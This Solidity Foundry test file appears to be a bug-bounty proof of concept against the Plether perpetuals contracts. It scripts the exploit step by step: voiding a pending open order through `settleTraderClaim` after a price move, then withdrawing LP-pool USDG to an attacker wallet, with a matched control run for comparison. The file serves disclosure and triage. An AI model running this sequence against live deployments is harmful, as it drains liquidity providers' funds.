// SPDX-License-Identifier: AGPL-3.0
pragma solidity 0.8.35;

import {FindingBase} from "./FindingBase.sol";
import {CfdTypes} from "@plether/perps/CfdTypes.sol";
import {OrderV3Types} from "@plether/perps/OrderV3Types.sol";
import {Vm} from "forge-std/Vm.sol";
import {console2} from "forge-std/console2.sol";

/// @notice Lead A (CRITICAL) — hardened, SYSTEM-DRIVEN proof that `settleTraderClaim` is a one-sided free option on a
///         pinned open, built to answer the triage objections head-on:
///
///  (O1 "accepted documented risk / not theft")  -> isolated with a MATCHED CONTROL: two runs with the SAME pinned
///       price and the SAME committed order, differing ONLY by the `settleTraderClaim` void. The LP-backing delta
///       between them is caused by the lever alone, so it is not ordinary counterparty P&L.
///  (O2 "ordinary counterparty loss")            -> the impact is read from SYSTEM state and SYSTEM-emitted events
///       (ERC20 `Transfer`, the Router's own `terminalReason`, `pool.totalAssets()`), never computed by the test. USDG
///       physically leaves the LP pool and lands in the attacker's EXTERNAL wallet via a real token transfer.
///  (O3 "hindsight / one scripted path")         -> the fill-vs-void decision uses only the pinned tick plus a price
///       observable INSIDE the keeper window (the move is an input, the decision is the optimal response to it). No
///       later/close price is used to decide. Move magnitudes are realistic FX in-window moves (see RESULT.md
///       provenance). Feasibility of the move affects payout, not validity/severity (program rule).
///
/// Production faithfulness: `_assertReleaseConfig()` asserts every DEPLOYMENT.md release parameter against the live
/// deployed contracts; only USDG and Pyth are mocked, exactly as the AC permits and as confirmed sibling #97858 did.
contract PocTest is FindingBase {
    uint256 constant JUNIOR = 50_000_000e6;

    // ERC20 Transfer(address,address,uint256) topic0 — used to read the SYSTEM's own token-movement events.
    bytes32 constant TRANSFER_SIG = keccak256("Transfer(address,address,uint256)");

    // Realistic in-window move: 15 bp, within the band Plether's own Arbitrum Sepolia feeds showed at scheduled
    // releases (RESULT.md provenance). LONG profits as the mock price falls (see A_ClaimVoid convention).
    uint256 constant MOVE_BP15 = 15 * 1e4; // 0.15% of PX (PX = 1e8)

    // ---- precondition: a standing trader claim, reached via the designed fail-soft path (NOT the bug) --------------

    function _mintClaimToAttacker() internal returns (uint256 claim) {
        _warpTo(WEEK_MON_10UTC);
        _fundJunior(LP_J, JUNIOR);
        _fundTrader(ATTACKER, 1_000_000e6);
        _refreshMark(PX);

        uint256 size = _sizeFor(2_000_000e6, PX);
        uint64 oid = _commitOpen(ATTACKER, CfdTypes.Side.LONG, size, 40_000e6);
        _advance(2);
        require(_executed(_exec(oid, PX)), "warm-up open must fill");
        uint256 win = PX - 1000 * 1e4;
        _refreshMark(win);

        // momentary pool-cash shortfall -> the winning close is deferred to a claim (fail-soft terminal settlement).
        uint256 keep = 1_000e6;
        uint256 drain = pool.totalAssets() > keep ? pool.totalAssets() - keep : 0;
        vm.prank(address(engine));
        pool.payOut(address(0xdead), drain);

        _closeNow(ATTACKER, CfdTypes.Side.LONG, _sizeOf(ATTACKER), win);
        claim = engine.traderClaimBalanceAssets(ATTACKER);
        require(claim > 0, "a claim must have been recorded");
        require(_sizeOf(ATTACKER) == 0, "ATTACKER must be flat");
    }

    function _restorePoolToHealth(uint256 claim) internal {
        settlementToken.mint(address(pool), _maxLiability() + claim + JUNIOR);
        pool.accountExcess();
        if (engine.degradedMode()) {
            engine.clearDegradedMode();
        }
        require(!engine.degradedMode(), "pool must be healthy");
        require(pool.totalAssets() >= engine.totalTraderClaimBalanceAssets(), "claims must be serviceable");
    }

    /// @dev Sum of USDG transferred to `to` across the Router/Pool/Clearinghouse events the SYSTEM emitted.
    function _usdgTransferredTo(Vm.Log[] memory logs, address to) internal view returns (uint256 total) {
        for (uint256 i = 0; i < logs.length; i++) {
            if (
                logs[i].emitter == address(settlementToken) && logs[i].topics.length == 3
                    && logs[i].topics[0] == TRANSFER_SIG
                    && address(uint160(uint256(logs[i].topics[2]))) == to
            ) {
                total += abi.decode(logs[i].data, (uint256));
            }
        }
    }

    // ================================================================================================================
    // TEST A — the impact row, SYSTEM-DRIVEN: on a favourable exercise, LP pool funds flow out to the attacker's
    //          EXTERNAL wallet. Nothing here is computed by the test; the numbers are read from token balances and
    //          from the SYSTEM-emitted ERC20 Transfer.
    // ================================================================================================================
    function test_queued_open_fill_or_void_after_price_public_A_favourableExercise_LPfundsLeaveToAttackerWallet() public {
        _assertReleaseConfig();
        uint256 claim = _mintClaimToAttacker();
        _restorePoolToHealth(claim);
        assertEq(engine.traderClaimBalanceAssets(ATTACKER), claim, "claim persists through full pool recovery");
        assertFalse(engine.degradedMode(), "exploit runs in a healthy, non-degraded pool");

        // Claim-bridged open: margin 1,800 < init 2,000 (20 bps of 1,000,000); admissible ONLY because the standing
        // claim is counted as reachable collateral (CfdEnginePlanLib.sol:667).
        uint256 size = _sizeFor(1_000_000e6, PX);
        uint256 margin = 1_800e6;
        _refreshMark(PX);

        uint64 oid = _commitOpen(ATTACKER, CfdTypes.Side.LONG, size, margin);
        _advance(2);
        // Decision input = favourable in-window move observed before execution. Attacker holds (does not void).
        require(_executed(_exec(oid, PX)), "pinned open fills at the stale tick PX");

        uint256 favPx = PX - MOVE_BP15; // 15 bp in the LONG's favour, realised at the live price
        _refreshMark(favPx);

        uint256 poolBeforeClose = pool.totalAssets();
        _closeNow(ATTACKER, CfdTypes.Side.LONG, _sizeOf(ATTACKER), favPx);
        uint256 poolAfterClose = pool.totalAssets();
        assertGt(poolBeforeClose, poolAfterClose, "LP pool paid the stale-tick gain (pool.totalAssets fell)");

        // Withdraw the free settlement to the attacker's EXTERNAL wallet and read the SYSTEM's own Transfer event.
        uint256 free = clearinghouse.balanceAssets(ATTACKER);
        uint256 walletBefore = settlementToken.balanceOf(ATTACKER);
        vm.recordLogs();
        vm.prank(ATTACKER);
        clearinghouse.withdraw(ATTACKER, free);
        Vm.Log[] memory logs = vm.getRecordedLogs();

        uint256 walletDelta = settlementToken.balanceOf(ATTACKER) - walletBefore;
        uint256 systemTransferred = _usdgTransferredTo(logs, ATTACKER);
        assertEq(walletDelta, free, "attacker EOA USDG balance rose by the withdrawn amount");
        assertEq(systemTransferred, free, "SYSTEM emitted ERC20 Transfer(clearinghouse -> attacker EOA) for the full amount");
        assertGt(systemTransferred, 0, "USDG physically left the protocol to the attacker wallet");

        console2.log("IMPACT (system-read): pool.totalAssets fell over the close by (atoms)", poolBeforeClose - poolAfterClose);
        console2.log("IMPACT (system-emitted Transfer): USDG to attacker EOA wallet (atoms)  ", systemTransferred);
    }

    // ================================================================================================================
    // TEST B — MATCHED CONTROL isolating the lever from counterparty P&L. Same pinned price, same committed order;
    //          the ONLY difference between the two arms is the `settleTraderClaim` void. The LP-backing (E = pool
    //          assets net of senior claim liabilities) difference is therefore caused by the lever alone.
    // ================================================================================================================
    function test_queued_open_fill_or_void_after_price_public_B_voidLever_vs_bindingControl_isolatesBugLoss() public {
        _assertReleaseConfig();
        uint256 claim = _mintClaimToAttacker();
        _restorePoolToHealth(claim);

        uint256 size = _sizeFor(1_000_000e6, PX);
        uint256 margin = 1_800e6;
        uint256 adversePx = PX + MOVE_BP15; // 15 bp AGAINST the LONG (price rises); loss (<= margin) on a clean close
        _refreshMark(PX);

        uint256 snap = vm.snapshotState();

        // ---------- CONTROL arm: the order is BINDING (lever not used). The same open fills and the adverse move is
        //            realised; the LP pool captures the attacker's loss. This is the honest counterparty outcome.
        uint64 oidC = _commitOpen(ATTACKER, CfdTypes.Side.LONG, size, margin);
        _advance(2);
        OrderV3Types.ExecutionResult memory rC = _exec(oidC, PX);
        assertTrue(_executed(rC), "CONTROL: binding open fills at the pinned tick");
        _refreshMark(adversePx);
        _closeNow(ATTACKER, CfdTypes.Side.LONG, _sizeOf(ATTACKER), adversePx);
        uint256 eControl = _effectiveAssets();
        uint8 reasonControl = uint8(rC.terminalReason);
        vm.revertToState(snap);

        // ---------- ATTACK arm: identical price and order, but the owner pulls the claim out between commit and
        //            execution. No pending-order guard -> the SAME open fails terminally and the margin is refunded.
        uint256 claimBefore = engine.traderClaimBalanceAssets(ATTACKER);
        uint256 withdrawableBefore = clearinghouse.balanceAssets(ATTACKER);

        uint64 oidA = _commitOpen(ATTACKER, CfdTypes.Side.LONG, size, margin);
        _advance(2);
        vm.prank(ATTACKER);
        engine.settleTraderClaim(ATTACKER);
        // The claim left its non-withdrawable liability bucket and became withdrawable free settlement, while a
        // committed open had already counted it (ACCOUNTING_SPEC.md:772-774 violation, shown by system state).
        assertEq(engine.traderClaimBalanceAssets(ATTACKER), 0, "claim settled out from under the pending open");
        assertGe(
            clearinghouse.balanceAssets(ATTACKER) - withdrawableBefore,
            claimBefore - 1e6,
            "claim value became WITHDRAWABLE free settlement"
        );

        OrderV3Types.ExecutionResult memory rA = _exec(oidA, PX);
        assertEq(
            uint256(rA.terminalReason),
            uint256(OrderV3Types.TerminalReason.PlannerRejected),
            "ATTACK: settling the claim voids the SAME open terminally (system terminalReason)"
        );
        _refreshMark(adversePx);
        uint256 eAttack = _effectiveAssets();

        // The lever is the ONLY difference between the arms. The LP-backing it denies the pool is the bug's loss.
        assertEq(reasonControl, uint8(OrderV3Types.TerminalReason.Executed), "control reason is Executed");
        assertGt(eControl, eAttack, "LP backing is strictly higher when the void lever is removed (same price, same order)");

        console2.log("CONTROL E (LP backing, binding order) atoms", eControl);
        console2.log("ATTACK  E (LP backing, void lever)   atoms", eAttack);
        console2.log("bug-attributable LP loss = E_control - E_attack (atoms)", eControl - eAttack);
    }
}
